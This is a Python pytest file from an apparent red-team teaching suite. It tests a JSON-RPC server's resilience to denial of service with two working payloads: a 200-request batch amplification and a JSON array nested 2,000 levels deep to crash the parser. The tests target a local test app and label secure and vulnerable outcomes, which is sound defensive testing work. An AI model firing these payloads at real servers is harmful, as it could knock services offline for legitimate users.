
"""
Batch Request Attacks (Server DoS)

Test the resilience of the server against resource exhaustion attacks via the JSON-RPC batch feature.
Focus on amplification (massive batches) and parser bombs (deep recursion).

This version uses raw JSON-RPC interactions to bypass client-side safeguards.
"""

import json
import pytest
import asyncio
import time
import sys

from helpers.protocol_helpers import send_raw_json
from helpers.teaching_guide import print_experiment_intro


def _exp_log(msg: str) -> None:
    print(f"[A04/5] {msg}")


def _exp_rpc(label: str, payload: object) -> None:
    try:
        pretty = json.dumps(payload, indent=2, ensure_ascii=False)
    except Exception:
        pretty = str(payload)
    print(f"[A04/5][JSON-RPC] {label}\n{pretty}")


@pytest.mark.asyncio
async def test_batch_amplification_dos(flask_app, redteam):
    """
    Batch Amplification (The 1:1000 Attack):
    Send a single packet containing 1,000 concurrent requests to exhaust server CPU/Memory.
    
    Uses raw JSON-RPC to send the batch array.
    """
    print_experiment_intro(
        title="Batch Request Amplification (DoS)",
        attack_category="Denial of Service / Resource Exhaustion",
        description=(
            "JSON-RPC 2.0 allows clients to send a 'batch' of requests in a single HTTP/Stdio "
            "packet (an array of request objects). A naive server processes these concurrently "
            "or sequentially without limits.\n\n"
            f"This test sends a single packet containing {200} `tools/list` calls. "
            "If the server tries to process all of them, it may spike CPU usage, run out of "
            "memory, or hang, denying service to legitimate users.\n\n"
            "Note: batch size is intentionally capped at 200 for local testing. A real\n"
            "amplification attack would use 10,000+ requests in a single packet."
        ),
        technique=(
            "1. Construct a JSON array containing 1,000 distinct `tools/list` requests\n"
            "2. Send the massive payload in a single write operation\n"
            "3. Measure response time and server stability"
        ),
        expected_behavior=(
            "SECURE behavior:\n"
            "• Server rejects the batch with 'Batch too large' error\n"
            "• OR Server processes a small subset and ignores the rest\n"
            "• OR Server enforces a strict limit (e.g., max 10 requests)\n\n"
            "VULNERABLE behavior:\n"
            "• Server attempts to process all 1,000 requests\n"
            "• Request times out (> 5-10s) due to load\n"
            "• Server crashes or becomes unresponsive"
        )
    )

    # 200 requests is enough to demonstrate the concept while staying
    # safe on a local machine; scale up in a dedicated lab environment.
    BATCH_SIZE = 200
    timeout_limit = 10.0
    
    # Payload Construction
    requests_batch = []
    for i in range(BATCH_SIZE):
        requests_batch.append({
            "jsonrpc": "2.0",
            "id": i,
            "method": "tools/list"
        })
    
    start_time = time.time()
    
    try:
        _exp_log(f"test_batch_amplification_dos: sending batch size={BATCH_SIZE}, timeout={timeout_limit}s")
        _exp_rpc("Batch payload", requests_batch)
        # Step 2: Send massive batch
        # We expect a list of results (or an error)
        response = await send_raw_json(requests_batch, timeout=timeout_limit)
        duration = time.time() - start_time
        _exp_log(f"received response type={type(response).__name__} in {duration:.2f}s")
        
        # Analyze response
        if isinstance(response, list):
            # Server processed the batch
            _exp_log(f"batch list response length={len(response)}")
            if len(response) == BATCH_SIZE:
                outcome = (
                    f"🚨 UNRESTRICTED BATCH PROCESSING: Server processed {len(response)}/{BATCH_SIZE} requests!\n\n"
                    f"Time taken: {duration:.2f}s\n"
                    f"The server allows batch requests without size limits. An attacker could\n"
                    f"scale this up to 10,000+ requests per packet to exhaust CPU/RAM (DoS).\n\n"
                    f"Note: batch was capped at {BATCH_SIZE} for local safety; a real attack\n"
                    f"would be significantly larger."
                )
            else:
                outcome = (
                    f"⚠️ PARTIAL PROCESSING: Server processed {len(response)}/{BATCH_SIZE} requests.\n"
                    f"It didn't crash, but it didn't explicitly reject the oversized batch either.\n"
                    f"Time taken: {duration:.2f}s"
                )
        elif isinstance(response, dict) and "error" in response:
            error_msg = response["error"].get("message", "")
            _exp_log(f"batch rejected with error={error_msg!r}")
            outcome = (
                f"✅ SAFE: Server rejected batch.\n"
                f"Error: {error_msg}\n"
                f"The server correctly identified and blocked the abusive batch request."
            )
        else:
            _exp_log("unexpected response format for batch request")
            outcome = f"⚠️ UNEXPECTED RESPONSE FORMAT: {str(response)[:100]}"

    except TimeoutError:
        _exp_log("batch request timed out")
        outcome = (
            f"🚨 DOS SUCCESSFUL (TIMEOUT): Server failed to respond within {timeout_limit}s.\n\n"
            f"The server likely attempted to process the massive batch and hung or crashed. "
            f"This confirms a Denial of Service vector."
        )
    except Exception as e:
        outcome = f"Exception during batch attack: {str(e)}"

    redteam.add_finding(
        title="DoS - Batch Amplification",
        description="Send a single packet containing 1,000 concurrent requests.",
        outcome=outcome
    )


@pytest.mark.asyncio
async def test_parser_recursion_bomb(flask_app, redteam):
    """
    JSON Parser Recursion Bomb:
    Send deeply nested JSON arrays to trigger a Stack Overflow or Recursion Error in the parser.
    
    Uses raw JSON-RPC.
    """
    print_experiment_intro(
        title="JSON Parser Recursion Bomb",
        attack_category="Denial of Service / Parser Exploit",
        description=(
            "Many JSON parsers use recursive descent algorithms. By sending a deeply nested "
            "structure (e.g., `[[[[...]]]]`), an attacker can trigger a `RecursionError` "
            "or `StackOverflow`, causing the server process to crash immediately.\n\n"
            "This test constructs a payload with 2,000 levels of nesting."
        ),
        technique=(
            "1. Temporarily increase client recursion limit to allow payload construction\n"
            "2. Construct a nested list 2,000 levels deep\n"
            "3. Send to server via raw transport\n"
            "4. Monitor for connection drop or crash"
        ),
        expected_behavior=(
            "SECURE behavior:\n"
            "• Server returns 'Parse Error' (-32700)\n"
            "• Server imposes a max nesting depth (e.g., 100)\n\n"
            "VULNERABLE behavior:\n"
            "• Connection drops immediately (Server Crash)\n"
            "• Internal Error 500 with stack trace referring to RecursionError"
        )
    )

    DEPTH = 2000
    
    # We need to increase our own limit to verify the server's limit
    original_limit = sys.getrecursionlimit()
    sys.setrecursionlimit(max(original_limit, DEPTH + 500))
    
    try:
        _exp_log(f"test_parser_recursion_bomb: constructing nested payload depth={DEPTH}")
        # Construct deeply nested payload: [[[[...]]]]
        # We start with a valid request inside the nest, though just the nest itself is usually enough to crash the parser
        payload = {"jsonrpc": "2.0", "method": "ping", "id": 1}
        for _ in range(DEPTH):
            payload = [payload]
            
        try:
            # Send payload
            # send_raw_json will use json.dumps, which works because we raised our limit
            _exp_log("sending recursion bomb payload")
            _exp_rpc("Recursion bomb payload shape", {
                "jsonrpc": "2.0",
                "id": 1,
                "method": "ping",
                "nestingDepth": DEPTH,
                "note": "Full payload omitted from log because it is intentionally 2000-level nested.",
            })
            response = await send_raw_json(payload, timeout=5.0)
            _exp_log(f"recursion response type={type(response).__name__}")
            
            if isinstance(response, dict) and "error" in response:
                error = response["error"]
                _exp_log(
                    f"recursion response error code={error.get('code')} "
                    f"message={error.get('message')!r}"
                )
                if error.get("code") == -32700:
                    outcome = (
                        f"✅ SAFE: Server returned Parse Error.\n"
                        f"The server correctly handled the deep nesting limit."
                    )
                else:
                    outcome = (
                        f"✅ SAFE: Server returned error: {error.get('message')}\n"
                        f"The server handled the request without crashing."
                    )
            else:
                _exp_log("server returned non-error response to deep nesting payload")
                outcome = (
                    f"❓ SURVIVED: Server responded with {str(response)[:100]}.\n"
                    f"The server was able to parse 2,000 levels of nesting without crashing. "
                    f"Consider increasing depth if the target is robust."
                )

        except TimeoutError:
            _exp_log("recursion bomb request timed out")
            outcome = (
                f"🚨 CRASH / TIMEOUT: Server dropped connection or hung.\n\n"
                f"Sending {DEPTH} levels of nesting caused the server to stop responding. "
                f"This strongly suggests a stack overflow or recursion crash in the JSON parser."
            )
        except Exception as e:
            _exp_log(f"recursion bomb exception: {type(e).__name__}: {str(e)[:80]}")
            if "Connection" in str(e) or "Stream" in str(e) or "broken" in str(e).lower():
                 outcome = (
                    f"🚨 SERVER CRASHED: Connection broke during request.\n"
                    f"Error: {str(e)}\n"
                    f"The server process likely terminated due to StackOverflow."
                )
            else:
                outcome = f"Exception during recursion attack: {str(e)}"

    except Exception as e:
        outcome = f"Setup failed: {str(e)}"
    finally:
        # Restore recursion limit
        sys.setrecursionlimit(original_limit)

    redteam.add_finding(
        title="DoS - JSON Recursion Bomb",
        description="Send deeply nested JSON arrays to trigger parser stack overflow.",
        outcome=outcome
    )